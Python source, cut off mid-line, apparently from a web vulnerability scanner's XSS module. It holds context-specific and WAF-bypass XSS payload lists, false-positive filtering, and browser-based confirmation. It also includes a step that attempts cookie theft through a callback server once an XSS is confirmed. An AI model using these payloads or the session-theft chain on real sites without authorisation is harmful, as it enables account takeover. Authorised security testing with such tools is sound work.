import html
import logging
import random
import re
import string
import time
import uuid
from typing import Any, Callable, List, Dict, Optional, TYPE_CHECKING
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

import requests as _requests

from websecure.scanners.base import BaseScanner
from websecure.core.egress import browser_launch_options
from websecure.core.mutator import Mutator

if TYPE_CHECKING:  # forward-ref only; no runtime import (avoids cycle)
    from websecure.core.xss_callback import CapturedSession

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Reflection Quality Scorer (Plan B — B4)
# ---------------------------------------------------------------------------

class ReflectionQualityScorer:
    """
    Scores the quality / exploitability of an XSS reflection.

    Returns a dict:
      score     — 0.0–1.0 composite exploitability signal
      escaped   — list of chars that were HTML-encoded (evidence of sanitisation)
      raw       — list of chars that survived unescaped (evidence of vulnerability)
      context   — detected HTML context string
      severity  — High / Medium / Low derived from score
      detail    — human-readable evidence string
    """

    # Characters critical for XSS payloads to execute
    _CRITICAL_CHARS: Dict[str, str] = {
        "<": "&lt;",
        ">": "&gt;",
        '"': "&quot;",
        "'": "&#39;",
        "/": "&#x2f;",
        "`": "&#x60;",
    }

    # Context scoring — how dangerous is each reflection context
    _CONTEXT_SCORES: Dict[str, float] = {
        "script":      1.0,   # direct JS execution
        "attr_double": 0.85,  # break out of attribute
        "attr_single": 0.85,
        "attr_unquoted": 0.85,
        "attr":        0.85,
        "html":        0.75,  # inject new tags
        "style":       0.60,  # CSS expression / tag break
        "comment":     0.50,  # break out of comment
    }

    @classmethod
    def score(
        cls,
        payload: str,
        response_text: str,
        context: str,
        baseline_text: str = "",
    ) -> Dict[str, Any]:
        result: Dict[str, Any] = {
            "score": 0.0,
            "escaped": [],
            "raw": [],
            "context": context,
            "severity": "Low",
            "detail": "",
        }

        if not payload or payload not in response_text:
            return result

        # Don't count if payload already in baseline (static content)
        if baseline_text and payload in baseline_text:
            return result

        # Find reflection position
        pos = response_text.find(payload)
        window = response_text[max(0, pos - 50): pos + len(payload) + 50]

        # Score each critical character
        char_score = 0.0
        for char, entity in cls._CRITICAL_CHARS.items():
            if char not in payload:
                continue
            # Check if the char appears encoded in the window
            encoded = any(
                enc.lower() in window.lower()
                for enc in [entity, f"%{ord(char):02x}", f"%{ord(char):02X}"]
            )
            if encoded:
                result["escaped"].append(char)
            else:
                result["raw"].append(char)
                char_score += 1.0 / max(len([c for c in cls._CRITICAL_CHARS if c in payload]), 1)

        # Context score
        ctx_score = cls._CONTEXT_SCORES.get(context, 0.50)

        # Executable indicator bonus
        exec_bonus = 0.0
        if re.search(r"<\s*script|on\w+\s*=|javascript:", window, re.I):
            exec_bonus = 0.15

        composite = min(char_score * 0.50 + ctx_score * 0.35 + exec_bonus, 1.0)
        result["score"] = round(composite, 3)

        if composite >= 0.75:
            result["severity"] = "High"
        elif composite >= 0.50:
            result["severity"] = "Medium"
        else:
            result["severity"] = "Low"

        escaped_str = f"escaped={result['escaped']}" if result["escaped"] else ""
        raw_str     = f"raw={result['raw']}"         if result["raw"]     else ""
        result["detail"] = (
            f"Reflection quality: score={composite:.2f} ctx={context} "
            + " ".join(filter(None, [raw_str, escaped_str]))
        )
        return result

# ---------------------------------------------------------------------------
# HTML-context executability check
# ---------------------------------------------------------------------------

# Characters that must survive unescaped for an XSS payload to be executable.
# Mapping: dangerous char -> its HTML entity encodings
_DANGEROUS_CHARS: Dict[str, List[str]] = {
    "<":  ["&lt;", "&#60;", "&#x3c;", "&#x3C;", "%3c", "%3C"],
    ">":  ["&gt;", "&#62;", "&#x3e;", "&#x3E;", "%3e", "%3E"],
    '"':  ["&quot;", "&#34;", "&#x22;", "%22"],
    "'":  ["&#39;", "&#x27;", "&apos;", "%27"],
}

# Chars that indicate an executable payload based on the payload type
_SCRIPT_INDICATORS  = re.compile(r"<\s*script", re.I)
_EVENT_INDICATORS   = re.compile(r"\bon\w+\s*=", re.I)
_HREF_INDICATORS    = re.compile(r"href\s*=\s*['\"]?\s*javascript:", re.I)
_SRC_INDICATORS     = re.compile(r"src\s*=\s*['\"]?\s*javascript:", re.I)


def _detect_reflection_context(html_text: str, canary: str) -> str:
    """
    Detect where `canary` appears in the HTML and return a context label:
      'script'    — inside a <script>...</script> block
      'attr'      — inside an HTML attribute value (quoted or unquoted)
      'comment'   — inside <!-- ... -->
      'style'     — inside a <style>...</style> block
      'html'      — bare HTML text node (default)

    Knowing the context lets us pick payloads most likely to execute
    without having to try every variant.
    """
    if not canary or canary not in html_text:
        return "html"

    pos = html_text.find(canary)
    # Inspect the 300 chars before the canary
    before = html_text[max(0, pos - 300): pos]

    # Inside a script block?
    last_open_script  = before.rfind("<script")
    last_close_script = before.rfind("</script")
    if last_open_script > last_close_script:
        return "script"

    # Inside a style block?
    last_open_style  = before.rfind("<style")
    last_close_style = before.rfind("</style")
    if last_open_style > last_close_style:
        return "style"

    # Inside an HTML comment?
    last_open_comment  = before.rfind("<!--")
    last_close_comment = before.rfind("-->")
    if last_open_comment > last_close_comment:
        return "comment"

    # Inside a tag / attribute value? Scan from the last '<' honouring quote
    # state: a '>' OUTSIDE quotes closes the tag (we're then in a text node).
    # [Fix] Eski sayım ("tırnak sayısı tekse attr") tag kapandıktan sonraki
    # metindeki tırnakları da sayıyordu: `<p class="a">metin "CANARY` → yanlışlıkla
    # attr_double. Ayrıca tırnaksız attribute (`<a href=CANARY>`) hiç tanınmıyordu
    # (eski analyze_reflection'daki HTML_ATTR_UNQUOTED yeteneği buraya taşındı).
    last_tag_start = before.rfind("<")
    if last_tag_start != -1:
        tag_section = before[last_tag_start:]
        quote = ""
        in_tag = True
        for ch in tag_section[1:]:
            if quote:
                if ch == quote:
                    quote = ""
            elif ch in ('"', "'"):
                quote = ch
            elif ch == ">":
                in_tag = False
                break
        if in_tag:
            if quote == '"':
                return "attr_double"
            if quote == "'":
                return "attr_single"
            # Tırnaksız değer: `name=deger` canary'ye boşluksuz bitişik
            if re.search(r"=[^\s\"'<>`]*$", tag_section):
                return "attr_unquoted"

    return "html"


# Context-optimised payload sets (short lists — tried FIRST before the wordlist)
_CTX_PAYLOADS: Dict[str, List[str]] = {
    "script": [
        # Already inside JS — just close the string/expression
        "';alert(1);//",
        "\";alert(1);//",
        "</script><script>alert(1)</script>",
        "`;alert(1);//",
        "-alert(1)-",
        "\\';alert(1);//",
    ],
    "attr_double": [
        "\" onmouseover=\"alert(1)",
        "\" autofocus onfocus=\"alert(1)",
        "\" onload=\"alert(1)",
        "\"><img src=x onerror=alert(1)>",
        "\"><script>alert(1)</script>",
    ],
    "attr_single": [
        "' onmouseover='alert(1)",
        "' autofocus onfocus='alert(1)",
        "'><img src=x onerror=alert(1)>",
        "'><script>alert(1)</script>",
    ],
    # Tırnaksız attribute değeri: boşlukla yeni attribute aç ya da tag'i kapat
    "attr_unquoted": [
        "x onmouseover=alert(1)",
        "x autofocus onfocus=alert(1)",
        "><img src=x onerror=alert(1)>",
        "><script>alert(1)</script>",
    ],
    "comment": [
        "-->alert(1)<!--",
        "--><script>alert(1)</script><!--",
        "--><img src=x onerror=alert(1)><!--",
    ],
    "style": [
        "</style><script>alert(1)</script>",
        "expression(alert(1))",
        "</style><img src=x onerror=alert(1)>",
    ],
    "html": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "\"><script>alert(1)</script>",
        "'><script>alert(1)</script>",
        "<details open ontoggle=alert(1)>",
    ],
}


def _context_payloads(context: str) -> List[str]:
    """Return the high-priority payloads for the detected context."""
    return list(_CTX_PAYLOADS.get(context, _CTX_PAYLOADS["html"]))


# İşaretleme olarak işlenen içerik türleri. application/json, text/plain, JS/CSS
# yanıtlarına yansıyan HTML tarayıcıda YÜRÜTÜLMEZ (JSON API'leri sorguyu ham geri
# döndürür → 3 sahte XSS türü üretiyordu). Content-Type yoksa tarayıcı koklar → işlenir.
_HTML_RENDERED_CT = ("html", "xml")


def _renders_as_html(resp: Any) -> bool:
    """Tarayıcı bu yanıtı işaretleme (HTML/XHTML/SVG) olarak mı işler?"""
    try:
        ct = str(resp.headers.get("Content-Type") or "").lower()
    except Exception as _swallowed:
        logger.debug("%s yutuldu: %r", "scanners.xss._renders_as_html", _swallowed)
        return True
    return not ct or any(t in ct for t in _HTML_RENDERED_CT)


def _is_xss_executable(payload: str, response_text: str) -> bool:
    """
    Return True only when the reflected payload retains its dangerous characters
    in an unescaped form that a browser would actually execute.

    Logic:
    1. Find the exact reflected occurrence of `payload` in `response_text`.
    2. For each dangerous character present in `payload`, verify it appears
       as a raw character (not as an HTML entity) in the surrounding context.
    3. Additionally require that the reflection context contains an executable
       indicator (<script, on*=, javascript:) with unescaped angle brackets or
       unquoted event handlers.

    A payload like `<script>alert(1)</script>` reflected as
    `&lt;script&gt;alert(1)&lt;/script&gt;` returns False.
    The same payload reflected literally returns True.
    """
    if not payload or payload not in response_text:
        return False

    # Collect which dangerous chars appear in the payload
    relevant_chars = [c for c in _DANGEROUS_CHARS if c in payload]
    if not relevant_chars:
        # Payload has no HTML breakout chars (< > " '). Such a payload can only
        # execute if it lands in an ALREADY-executable context — a javascript:
        # URI inside an href/src, an event-handler value, or inside a live
        # <script>. html.escape() leaves ':' '/' '(' ')' untouched, so a payload
        # like `javascript://%0aalert(1)` survives verbatim through a sanitised
        # text node yet is completely inert there. Require an executable context;
        # a bare reflection in a text node is a false positive (was reported High
        # on the html.escape'd benchmark endpoint).
        pos0 = response_text.find(payload)
        win0 = response_text[max(0, pos0 - 40): pos0 + len(payload) + 5]
        if (_HREF_INDICATORS.search(win0) or _SRC_INDICATORS.search(win0)
                or _EVENT_INDICATORS.search(win0) or _SCRIPT_INDICATORS.search(win0)):
            return True
        logger.debug(
            "[XSS] Payload has no breakout chars and no executable context "
            f"— not executable (FP guard): {payload[:50]!r}"
        )
        return False

    # Find the reflection position and inspect a window around it
    pos = response_text.find(payload)
    window_start = max(0, pos - 20)
    window_end   = min(len(response_text), pos + len(payload) + 20)
    window        = response_text[window_start:window_end]

    for char in relevant_chars:
        # Check: does the window contain the char's entity form instead of raw char?
        for entity in _DANGEROUS_CHARS[char]:
            if entity.lower() in window.lower():
                # Found encoded form — this char is sanitised; payload won't execute
                logger.debug(
                    f"[XSS] Payload reflected but '{char}' is HTML-encoded "
                    f"(found '{entity}') — skipping false positive"
                )
                return False

    # Payload is reflected with raw dangerous chars — confirm an executable context
    has_exec_context = (
        _SCRIPT_INDICATORS.search(window)
        or _EVENT_INDICATORS.search(window)
        or _HREF_INDICATORS.search(window)
        or _SRC_INDICATORS.search(window)
    )
    if not has_exec_context:
        # Reflected inside plain text node or attribute value without event handler
        logger.debug(
            "[XSS] Payload reflected with raw chars but no executable context detected "
            "— flagging as medium-confidence"
        )
        # Still return True — a penetration tester should verify; we just lower confidence
        # via the caller (dom_verify step will confirm or deny execution)
    return True


class XSSScanner(BaseScanner):
    """
    Robust Cross-Site Scripting (XSS) Scanner.
    Features:
    - Reflected XSS detection via canary with baseline comparison
    - Context-aware payload selection
    - WAF Evasion/Polyglot support
    - Parallel payload testing via BaseScanner.run_parallel_probes()
    """

    name = "xss"
    phase = "offensive"

    MAX_WORKERS = 6        # parallel threads
    MAX_URL_PAYLOADS = 200 # tüm wordlist denenir (yüksek kapsamlı)
    MAX_FORM_PAYLOADS = 50 # form input'ları için de tam kapsam

    def __init__(self, session=None, results: Dict = None, debug=False, oast_domain: str = None):
        super().__init__(session, results, debug)
        self.canary_prefix = "wsxss"
        self._seen_url_params: set = set()   # (normalized_url, param_name) — test edilenleri izle
        self._oast_domain: Optional[str] = oast_domain

        # Context-aware payload sets — tried first before the wordlist
        self._context_payloads: Dict[str, List[str]] = {
            "script": [
                "</script><script>alert(document.domain)</script>",
                "';alert(document.domain)//",
                "\";alert(document.domain)//",
                "`;alert(document.domain)//",
                "-alert(document.domain)-",
                "'+alert(document.domain)+'",
                "\"+alert(document.domain)+\"",
                "javascript:alert(document.domain)",
            ],
            "attr": [
                "\" onmouseover=\"alert(document.domain)",
                "' onmouseover='alert(document.domain)",
                "\" autofocus onfocus=\"alert(document.domain)",
                "\" onload=\"alert(document.domain)",
                "\"><img src=x onerror=alert(document.domain)>",
                "\"><svg onload=alert(document.domain)>",
                "\" style=\"animation-name:x\" onanimationstart=\"alert(document.domain)",
            ],
            "html": [
                "<script>alert(document.domain)</script>",
                "<img src=x onerror=alert(document.domain)>",
                "<svg onload=alert(document.domain)>",
                "<body onload=alert(document.domain)>",
                "<details open ontoggle=alert(document.domain)>",
                "<video src=1 onerror=alert(document.domain)>",
                "<audio src=1 onerror=alert(document.domain)>",
                "<iframe srcdoc=\"<script>alert(parent.document.domain)</script>\">",
                "<input autofocus onfocus=alert(document.domain)>",
                "<select autofocus onfocus=alert(document.domain)>",
                "<textarea autofocus onfocus=alert(document.domain)>",
                "<!--<img src=--><img src=x onerror=alert(document.domain)//>",
            ],
            "comment": [
                "--><script>alert(document.domain)</script>",
                "--><img src=x onerror=alert(document.domain)>",
                "--><svg onload=alert(document.domain)>",
            ],
            "style": [
                "}</style><script>alert(document.domain)</script>",
                "expression(alert(document.domain))",
                "</style><img src=x onerror=alert(document.domain)>",
            ],
            # attr_double / attr_single map to "attr" semantics
            "attr_double": [
                "\" onmouseover=\"alert(document.domain)",
                "\" autofocus onfocus=\"alert(document.domain)",
                "\" onload=\"alert(document.domain)",
                "\"><img src=x onerror=alert(document.domain)>",
                "\"><svg onload=alert(document.domain)>",
            ],
            "attr_single": [
                "' onmouseover='alert(document.domain)",
                "' autofocus onfocus='alert(document.domain)",
                "'><img src=x onerror=alert(document.domain)>",
                "'><svg onload=alert(document.domain)>",
            ],
            "attr_unquoted": [
                "x onmouseover=alert(document.domain)",
                "x autofocus onfocus=alert(document.domain)",
                "><img src=x onerror=alert(document.domain)>",
                "><svg onload=alert(document.domain)>",
            ],
        }

        # WAF bypass payload variants
        self._waf_bypass_payloads: List[str] = [
            "<ScRiPt>alert(document.domain)</ScRiPt>",
            "<SCRIPT>alert(document.domain)</SCRIPT>",
            "<img src=x OnErRoR=alert(document.domain)>",
            "<svg/onload=alert(document.domain)>",
            "<svg\tonload=alert(document.domain)>",
            "<svg\nonload=alert(document.domain)>",
            "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
            "<img src=x onerror=alert`1`>",
            "<img src=x onerror=alert(1)//",
            "<details/open/ontoggle=alert(document.domain)>",
            "<marquee onstart=alert(document.domain)>",
            "<isindex type=image src=1 onerror=alert(document.domain)>",
            "<object data=javascript:alert(document.domain)>",
            "<embed src=javascript:alert(document.domain)>",
            "javascript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(document.domain)//\\x3e",
            "\"><img src=x onerror=alert(document.domain)><\"",
        ]

    def _gen_canary(self) -> str:
        # Include hyphens so the canary cannot be a valid Base32/Base64/hex string
        token = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        uid = str(uuid.uuid4())[:4]
        return f"{self.canary_prefix}-{token}-{uid}"


    def _verify_xss_reflection(self, response_text: str, payload: str, context: str) -> Dict:
        """
        Payload'ın response'da nasıl yansıdığını analiz et.
        Returns: {"reflected": bool, "encoded": bool, "executable": bool, "confidence": str}
        """
        result: Dict = {
            "reflected": False,
            "encoded": False,
            "executable": False,
            "confidence": "none",
        }

        if not payload:
            return result

        if payload not in response_text:
            # Entity-encoded reflection kontrolü
            encoded_form = html.escape(payload)
            if encoded_form != payload and encoded_form in response_text:
                result["reflected"] = True
                result["encoded"] = True
                result["confidence"] = "low"  # encoded = sanitized = not exploitable
            return result

        result["reflected"] = True

        # Payload execute edilebilir mi? Context'e göre kontrol et
        if context == "script":
            if any(c in response_text for c in ["alert(", "alert`", "onerror=", "onload="]):
                result["executable"] = True
                result["confidence"] = "high"
            else:
                result["confidence"] = "medium"
        elif context in ("html", "comment"):
            if re.search(
                r'<\s*(script|img|svg|iframe|object|embed|video|audio|details)',
                response_text,
                re.I,
            ):
                result["executable"] = True
                result["confidence"] = "high"
            elif "<" in response_text and ">" in response_text:
                result["confidence"] = "medium"
            else:
                result["encoded"] = True
                result["confidence"] = "low"
        elif context in ("attr", "attr_double", "attr_single", "attr_unquoted"):
            if re.search(r'on\w+\s*=\s*["\']?alert', response_text, re.I):
                result["executable"] = True
                result["confidence"] = "high"
            elif '"' in response_text or "'" in response_text:
                result["confidence"] = "medium"
            else:
                result["confidence"] = "low"
        elif context == "style":
            if re.search(r'(</style>|expression\s*\()', response_text, re.I):
                result["executable"] = True
                result["confidence"] = "high"
            else:
                result["confidence"] = "medium"
        else:
            # Default: reflected but context unknown
            result["confidence"] = "medium"

        return result

    def run(self, url, results: Dict = None, **kwargs):
        if results is not None:
            self.results = results

        urls = url if isinstance(url, list) else [url]
        for u in urls:
            self.scan_url(u)

        pages_with_forms = self.results.get("forms_meta", [])
        if pages_with_forms:
            all_forms = []
            for page in pages_with_forms:
                if "forms" in page:
                    all_forms.extend(page["forms"])
            if all_forms:
                self.scan_forms(all_forms)

        # --- Adım 4 eklentileri -------------------------------------------
        self._run_advanced_xss_phase(urls)

    def scan_url(self, url: str):
        parsed = urlparse(url)
        params = parse_qsl(parsed.query)
        if not params:
            return

        logger.info(f"[XSS] Scanning URL params: {url}")

        # Baseline — uses BaseScanner.fetch_baseline() (proper error logging)
        baseline_resp = self.fetch_baseline(url, timeout=8)
        baseline_text = baseline_resp.text if baseline_resp else ""

        for param_name, _ in params:
            canary = self._gen_canary()
            if canary in baseline_text:
                continue

            invoked = self.inject_param(url, param_name, canary)
            try:
                probe_res = self.session.get(invoked, timeout=8)
                if canary not in probe_res.text:
                    continue  # param not reflected, no point fuzzing
            except _requests.exceptions.Timeout as exc:
                logger.debug(f"[XSS] Canary probe timed out for {invoked}: {exc!r}")
                continue
            except _requests.exceptions.ConnectionError as exc:
                logger.debug(f"[XSS] Canary probe connection error for {invoked}: {exc!r}")
                continue
            except _requests.exceptions.RequestException as exc:
                logger.warning(f"[XSS] Canary probe failed for {invoked}: {exc!r}")
                continue

            # Detect HTML context — choose context-appropriate payloads
            ctx = _detect_reflection_context(probe_res.text, canary)

            # Dedup: skip (url, param) combinations already tested this run
            combo_key = (url.split("?")[0], param_name)
            if combo_key in self._seen_url_params:
                continue
            self._seen_url_params.add(combo_key)

            # Parameter reflects input — fuzz with context-aware payloads
            self._fuzz_xss_parallel(url, param_name, baseline_text, context=ctx)

    def _fuzz_xss_parallel(self, url: str, param_name: str, baseline_text: str,
                           context: str = "html"):
        base_payloads = self.get_smart_payloads("xss", param_name)
        if not base_payloads:
            base_payloads = [
                "<script>alert(1)</script>",
                "\"><script>alert(1)</script>",
                "<img src=x onerror=alert(1)>",
                "javascript:alert(1)",
                "'-alert(1)-'",
            ]

        # Context-aware payload selection — use richer self._context_payloads first,
        # then fall back to the module-level _CTX_PAYLOADS helper for compatibility.
        ctx_specific = self._context_payloads.get(context, self._context_payloads.get("html", []))
        ctx_legacy = _context_payloads(context)
        ctx_combined = list(ctx_specific)
        for p in ctx_legacy:
            if p not in ctx_combined:
                ctx_combined.append(p)

        # Add WAF bypass payloads after context-specific ones
        waf_payloads = [p for p in self._waf_bypass_payloads if p not in ctx_combined]

        payloads = ctx_combined + waf_payloads + [
            p for p in list(base_payloads)
            if p not in ctx_combined and p not in waf_payloads
        ]
        payloads = payloads + Mutator.mutate_polyglot("alert(1)")
        if len(payloads) > self.MAX_URL_PAYLOADS:
            # Always keep the context-specific + WAF bypass ones; sample from the rest
            keep_n = len(ctx_combined) + len(waf_payloads)
            keep = payloads[:keep_n]
            rest_pool = payloads[keep_n:]
            sample_n = min(self.MAX_URL_PAYLOADS - keep_n, len(rest_pool))
            rest = random.sample(rest_pool, sample_n) if sample_n > 0 else []
            payloads = keep + rest

        def probe(payload: str) -> Optional[Dict]:
            actual = payload
            if random.random() < 0.2:
                mutated = Mutator.mutate_xss(payload)
                actual = random.choice(mutated) if mutated else payload

            invoked = self.inject_param(url, param_name, actual)
            try:
                res = self.session.get(invoked, timeout=8)
            except _requests.exceptions.Timeout as exc:
                logger.debug(f"[XSS] Probe timed out for {invoked}: {exc!r}")
                return None
            except _requests.exceptions.ConnectionError as exc:
                logger.debug(f"[XSS] Probe connection error for {invoked}: {exc!r}")
                return None
            except _requests.exceptions.RequestException as exc:
                logger.warning(f"[XSS] Probe request failed for {invoked}: {exc!r}")
                return None

            # Baseline status code comparison: if both baseline and response are 404 -> FP
            if res.status_code == 404:
                baseline_status = 0
                try:
                    bl = self.session.get(url, timeout=8)
                    baseline_status = bl.status_code
                except Exception as _fix_e:
                    logger.debug(f"[scanners.xss] {type(_fix_e).__name__}: {_fix_e!r}")
                if baseline_status == 404:
                    return None  # both 404 -> false positive

            if not _renders_as_html(res):
                return None  # JSON/düz metin yanıtında yansıma yürütülmez
            # Use _verify_xss_reflection for precise reflection analysis
            reflection = self._verify_xss_reflection(res.text, actual, context)

            if not reflection["reflected"]:
                return None

            # Payload XSS-capable chars içermiyorsa (base32/random string echo) FP'dir
            if not re.search(r'[<>\'\"=\(\)\{\}\$`;]', actual):
                return None  # Sadece alfanümerik string yansıması — gerçek XSS değil

            if reflection["encoded"]:
                logger.debug(f"[XSS] Payload encoded in response — skipping: {actual[:50]!r}")
                return None
            if reflection["confidence"] == "none":
                return None

            # Additional check: payload must not be in baseline
            if actual in baseline_text:
                return None

            # Legacy executable guard for extra safety
            if not _is_xss_executable(actual, res.text):
                return None

            # Plan B (B4): Reflection quality scoring — enriches evidence chain
            rq = ReflectionQualityScorer.score(actual, res.text, context, baseline_text)
            # Drop very low quality reflections (all chars escaped = sanitised)
            if rq["escaped"] and not rq["raw"]:
                logger.debug(
                    f"[XSS] All dangerous chars escaped in reflection — suppressing: {actual[:50]!r}"
                )
                return None

            return {
                "vuln_type": "Reflected XSS",
                "url": url,
                "param": param_name,
                "payload": actual,
                "detection_method": "reflection",
                "confidence": reflection["confidence"],
                "_executable": reflection["executable"],
                "_rq_score": rq["score"],
                "_rq_detail": rq["detail"],
                "_rq_severity": rq["severity"],
            }

        hits = self.run_parallel_probes(probe, payloads, max_workers=self.MAX_WORKERS)
        ato_gen = XSSToATOChain()
        for hit in hits:
            dom_confirmed = self._dom_verify_xss(url, param_name, hit.get("payload", ""))
            hit_confidence = hit.get("confidence", "medium")
            executable = hit.pop("_executable", False)
            rq_score  = hit.pop("_rq_score",   0.0)
            rq_detail = hit.pop("_rq_detail",  "")
            hit.pop("_rq_severity", None)  # strip internal key from **hit spread; severity derived below

            # FALSE-POSITIVE GUARD: a reflection that is neither executable (its
            # dangerous chars did not survive in an executable context) nor
            # confirmed by the DOM engine is not a demonstrable XSS — it is just
            # input being echoed (every search page echoes its query). Reporting
            # it inflates findings with unverifiable Medium "manual check"
            # entries (the html.escape'd benchmark endpoint produced exactly such
            # a false positive). Require executable OR DOM-confirmed to report.
            if not executable and not dom_confirmed:
                logger.debug(
                    "[XSS] Reflection not executable and DOM-unconfirmed — "
                    f"suppressing FP: {str(hit.get('payload',''))[:50]!r}"
                )
                continue

            # Severity: DOM confirmation > quality score > confidence > executable flag
            if dom_confirmed:
                severity = "High"
            elif rq_score >= 0.75 or (hit_confidence == "high" and executable):
                severity = "High"
            elif rq_score >= 0.50 or hit_confidence == "medium":
                severity = "Medium"
            else:
                severity = "Low"

            if dom_confirmed:
                evidence_str = "Payload reflected + Playwright DOM execution CONFIRMED"
            else:
                evidence_str = (
                    f"Payload reflected (confidence={hit_confidence}, executable={executable})"
                    + (f" | {rq_detail}" if rq_detail else "")
                    + " — DOM unconfirmed, manual check recommended"
                )

            self.report_finding(
                severity=severity,
                evidence=evidence_str,
                verified=dom_confirmed,
                confidence="high" if dom_confirmed else hit_confidence,
                detection_method=hit.get("detection_method", "reflection"),
                reflection_quality=round(rq_score, 3),
                **{k: v for k, v in hit.items() if k not in ("confidence", "detection_method", "severity")},
            )
            # XSS -> ATO: DOM onaylıysa gerçek cookie theft dene
            if dom_confirmed:
                xss_payload_used = hit.get("payload", "")
                # 1. Gerçek execution — callback server ile cookie theft
                captured = ato_gen.execute(
                    xss_url=url,
                    param=param_name,
                    xss_payload=xss_payload_used,
                    results=self.results,
                )
                # 2. Bulguya ATO bilgisini ekle (gerçek capture veya PoC)
                ato = ato_gen.generate_poc(url, param_name, xss_payload_used)
                ato["verified"] = True
                ato["detection_method"] = "dom_playwright"
                ato["ato_executed"] = captured is not None
                ato["ato_verified"] = captured.verified if captured else False
                if captured:
                    ato["ato_cookie_count"] = len(captured.cookies)
                    ato["ato_ls_keys"] = len(captured.local_storage)
                    ato["ato_raw_cookie"] = captured.raw_cookie_str[:200]
                self.report_finding(severity="Critical", **{k: v for k, v in ato.items() if k != "severity"})

    def _dom_verify_xss(self, url: str, param_name: str, payload: str) -> bool:
        """
        Playwright ile XSS'i DOM'da doğrular: window.__xss_confirmed ayarlanmışsa True döner.
        Playwright yoksa veya hata alınırsa sessizce False döner.
        """
        try:
            from playwright.sync_api import sync_playwright
        except ImportError:
            logger.debug("[XSS] Playwright yüklü değil; DOM doğrulaması atlandı")
            return False

        # Onay payload'u: alert(1) yerine window.__xss_confirmed=1 yaz
        confirm_payload = (
            payload
            .replace("alert(1)", "window.__xss_confirmed=1")
            .replace("confirm(1)", "window.__xss_confirmed=1")
            .replace("prompt(1)", "window.__xss_confirmed=1")
        )
        if "window.__xss_confirmed" not in confirm_payload:
            confirm_payload = '<img src=x onerror="window.__xss_confirmed=1">'

        parsed = urlparse(url)
        params = dict(parse_qsl(parsed.query))
        params[param_name] = confirm_payload
        test_url = urlunparse(parsed._replace(query=urlencode(params)))

        try:
            with sync_playwright() as pw:
                browser = pw.chromium.launch(**browser_launch_options(session=self.session))
                page = browser.new_page()
                page.goto(test_url, timeout=10000, wait_until="domcontentloaded")
                page.wait_for_timeout(1500)
                confirmed = page.evaluate("() => !!window.__xss_confirmed")
                browser.close()
                return bool(confirmed)
        except Exception as exc:
            logger.debug(f"[XSS] DOM doğrulama hatası ({test_url}): {exc!r}")
            return False

    # --- Adım 4: Advanced XSS Integration --------------------------------

    def _inject_param_fn(self, url: str, param: str, payload: str) -> str:
        """Adapter: wraps inject_param for use as Callable by standalone probers."""
        return self.inject_param(url, param, payload)

    def _run_advanced_xss_phase(self, urls: List[str]) -> None:
        """
        Orchestrates Adım 4 advanced XSS probers:
        mXSS, DOM Clobbering, CSP bypass, Trusted Types,
        Prototype Pollution, Template Literal, Blind XSS, XSS->ATO.
        """
        mxss_prober    = MutationXSSProber()
        clobber_prober = DOMClobberingProber()
        csp_analyzer   = CSPAnalyzer()
        tt_prober      = TrustedTypesBypassProber()
        pp_prober      = PrototypePollutionXSSProber()
        tl_prober      = TemplateLiteralInjectionProber()
        blind_prober   = BlindXSSProber(oob_host=self._oast_domain)
        ato_gen        = XSSToATOChain()

        for url in urls[:10]:
            parsed = urlparse(url)
            params = [p for p, _ in parse_qsl(parsed.query)]
            if not params:
                continue

            # CSP analysis — one GET per URL
            csp_info: Dict[str, Any] = {"present": False}
            csp_bypasses: List[str] = []
            try:
                resp0 = self.session.get(url, timeout=8)
                csp_info = csp_analyzer.analyze(resp0)
                csp_bypasses = csp_analyzer.get_bypass_payloads(csp_info)
                if csp_bypasses:
                    logger.info("[XSS] CSP detected on %s -> %d bypass payloads", url, len(csp_bypasses))
            except Exception as _fix_e:
                logger.debug(f"[scanners.xss] {type(_fix_e).__name__}: {_fix_e!r}")

            # Prototype pollution — URL-level, no specific param
            for f in pp_prober.probe(url, self.session):
                self.report_finding(severity="High", confidence="medium", detection_method="proto_pollution", **{k: v for k, v in f.items() if k not in ("confidence", "detection_method", "severity")})

            for param in params[:5]:
                inject_fn = self._inject_param_fn

                # mXSS
                for f in mxss_prober.probe(url, param, self.session, inject_fn):
                    self.report_finding(severity="High", confidence="medium", detection_method="mxss", **{k: v for k, v in f.items() if k not in ("confidence", "detection_method", "severity")})

                # DOM Clobbering
                for f in clobber_prober.probe(url, param, self.session, inject_fn):
                    self.report_finding(severity="Medium", confidence="low", detection_method="dom_clobbering", **{k: v for k, v in f.items() if k not in ("confidence", "detection_method", "severity")})

                # CSP bypass payloads
                for payload in csp_bypasses[:6]:
                    try:
                        injected = inject_fn(url, param, payload)
                        r = self.session.get(injected, timeout=8)
                        if payload in r.text:
                            finding = {
                                "vuln_type": "CSP Bypass XSS",
                                "url": url,
                                "param": param,
                                "payload": payload,
                                "evidence": f"CSP bypass reflected; policy: {csp_info.get('raw','')[:100]}",
                            }
                            self.report_finding(severity="High", confidence="medium", detection_method="csp_bypass", **finding)
                            # Generate ATO PoC for confirmed CSP bypass.
                            # BUG FIX: generate_poc() dict contains "severity" and other
                            # keys that conflict with report_finding() explicit keyword args.
                            # Extract only what we need instead of blind **unpacking.
                            ato = ato_gen.generate_poc(url, param, payload)
                            self.report_finding(
                                vuln_type=ato.get("vuln_type", "XSS -> Account Takeover (PoC)"),
                                url=url,
                                param=param,
                                payload=payload,
                                severity="Critical",
                                confidence=ato.get("confidence", "high"),
                                extra={
                                    "pocs": ato.get("pocs", {}),
                                    "attacker_host": ato.get("attacker_host", ""),
                                    "session_id": ato.get("session_id", ""),
                                    "ato_source": "csp_bypass",
                                },
                            )
                    except Exception as _csp_exc:
                        logger.debug(f"[XSS] CSP bypass PoC reporting failed for {url}: {_csp_exc!r}")

                # Trusted Types bypass — yalnız sayfa TT'yi ZORLUYORSA anlamlıdır.
                # Eskiden CSP'siz her yansıyan parametrede "bypass" raporlanıyordu:
                # zorlanmayan bir politika atlatılamaz, bu sadece aynı yansımalı
                # XSS'in kopyasıydı (tek açık için 5 ek Medium).
                _tt_enforced = "require-trusted-types-for" in str(
